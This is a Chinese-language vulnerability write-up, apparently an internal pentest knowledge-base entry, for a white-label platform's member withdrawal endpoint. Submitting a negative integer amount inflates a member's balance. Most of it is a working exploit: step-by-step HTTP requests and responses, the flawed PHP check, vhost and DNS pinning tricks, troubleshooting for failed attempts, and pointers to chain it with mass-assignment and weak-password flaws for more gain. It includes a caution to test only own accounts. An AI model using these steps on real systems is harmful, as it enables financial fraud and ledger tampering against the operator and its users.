# 白标 /dock 会员提现：未校验金额符号 → 负数建单虚增余额

## 结论
`POST /dock/member/withdrawal/add` 对 `money` 只做数值化 `*1` 和 `is_float()` 拦小数，
**没有** `money > 0`、`minWithdrawMoney`、`money <= balance` 任一校验。
提交负整数时服务端正常建单，并按「余额 - money」记账，等价于 **余额 += |money|**，账户余额被凭空增加。

## 前置条件
1. 任一有效会员 token，放 `token:` 请求头（32 位十六进制；不是 `Authorization`）。
2. 会员已绑定银行卡，且知道 `bankId` 与卡 `password`
   （本项目 `/dock/member/bank/all` 明文返回卡 id 与 password，可自取）。
3. 会员账户 `status != noWithdraw`（被禁提会被拦）。
4. 必须钉对 Host/SNI（一台 IP 承载多个白标 vhost），直连 443、绕开本机代理/TUN；
   DNS 为 fake-IP 时用 `--resolve` 钉真实 A。

## 指纹 / 基线（可选）
- `POST /dock/system/config/get` 匿名 200 + `errCode:0`（见关联 KB 704）。
- 未登录固定 36B `{"errCode":-10,"errMsg":"未登陆"}`（「陆」字可作指纹）。

## 复现步骤

### 0) 记录初始余额
```http
POST /dock/member/member/currentUser HTTP/1.1
Host: <vhost>
token: <member token>
Content-Type: application/json

{}
```
```json
HTTP/1.1 200
{"errCode":0,"data":{"money":"15000.00","status":"normal"}}
```

### 1) 负数金额建单
```http
POST /dock/member/withdrawal/add HTTP/1.1
Host: <vhost>
token: <member token>
Content-Type: application/json

{"money":"-100","bankId":"<本人卡id>","password":"<卡密码>"}
```
```json
HTTP/1.1 200
{"errCode":0,"errMsg":"ok"}
```

### 2) 余额已被虚增
```http
POST /dock/member/member/currentUser HTTP/1.1
Host: <vhost>
token: <member token>
Content-Type: application/json

{}
```
```json
HTTP/1.1 200
{"errCode":0,"data":{"money":"15100.00"}}
```
`15000.00 → 15100.00`，增加额 = |money|。

### 3) 负数提现单真实落地
```http
POST /dock/member/withdrawal/all HTTP/1.1
Host: <vhost>
token: <member token>
Content-Type: application/json

{}
```
```json
HTTP/1.1 200
{"errCode":0,"dataSet":[{"id":127672,"money":"-100.00","realMoney":"-100.00","status":"created"}]}
```

### 4) 复现性 / 冲正观察
- 再发 `{"money":"-1",...}` → 200 `errCode:0`，新单 `money="-1.00"`，余额 `15001.00` 并保持数分钟。
- 后台 `/control/member/withdrawal/all` 同样能看到该负数单（`realMoney=-100.00`）。
- cron 把异常单置 `error` 后，退款逻辑按 `余额 += money` 执行，负数单反向冲正，余额回落到 15000.00。
  即「余额虚增是暂时的，但负单和账目异常是真实写入的」。

## 判据（三条同时成立）
1. `withdrawal/add` 返回 `errCode = 0`；
2. `withdrawal/all` 出现 `money` 为负的新单；
3. `currentUser.money` **增加** |money|（不是减少）。
只有 `errCode=0` 而余额方向不对/无新单 → 打到别的 vhost、命中频控或参数错误，不算成立。

## 源码层（校验链缺失）
`Withdrawal.php` add 方法（约 line 56 起）：
```php
$input['money'] = $input['money'] * 1;
if (is_float($input['money'])) return error('只能提取整数金额');
```
前后均无 `money > 0` / `minWithdrawMoney` / `money <= balance` 判断。
`*1` 只做类型转换：`"-100"` 转成 int 通过；`"-100.00"` 转成 float 会被 `is_float` 拦下。

## 失败时的常见原因
- `{"errCode":-10,"errMsg":"未登陆"}`：token 放错头（应 `token:`）或已过期。
- `errCode≠0`「提交参数错误」：`bankId` 不属于本人（有归属校验）、卡 password 错、
  账户 `status` 为 `noWithdraw`（禁提），或命中 Cache 频控。
- 打不到应用 / 落到默认站：Host 与 SNI 不一致，或代理改写了 DNS
  （`--resolve` 钉 IP + `--noproxy '*'`）。
- 报「只能提取整数金额」：金额传了 `-100.00` 这类浮点、千分位或货币符号。

## 副作用与注意
- **写操作**：真实建提现单、真实改余额。只在自有测试账户上做，不要动真实用户。
- 余额增加在后台可见（负数 `realMoney`），cron 冲正会扣回，不要把它当成稳定入账。
  它真正值钱的地方是：负单制造 + 冲正的时间窗、账目污染，以及与刷高余额类接口的组合。
- 未发现 mass-assignment：请求里附带 `status` / `adminId` / `realMoney` / `orderNum` 均被忽略。

## 关联条目
- 同端点「未校验最低提现额度」（low，原文明确「负数是否被接受需另行验证」，本条即该验证）：`pad-dock-member-withdrawal-add-no-min-amount-server-side`（KB 711）
- 同产品 `/dock/member/member/updateUser` 批量赋值可自写余额/token：`pad-dock-member-updateuser-mass-assignment-balance-credit-to`（KB 690）
- 同产品 `/dock/system/config/get` 未授权：`whitelabel-dock-system-config-get-unauth`（KB 704）
- 进 /control 后台弱口令面：KB 679、KB 687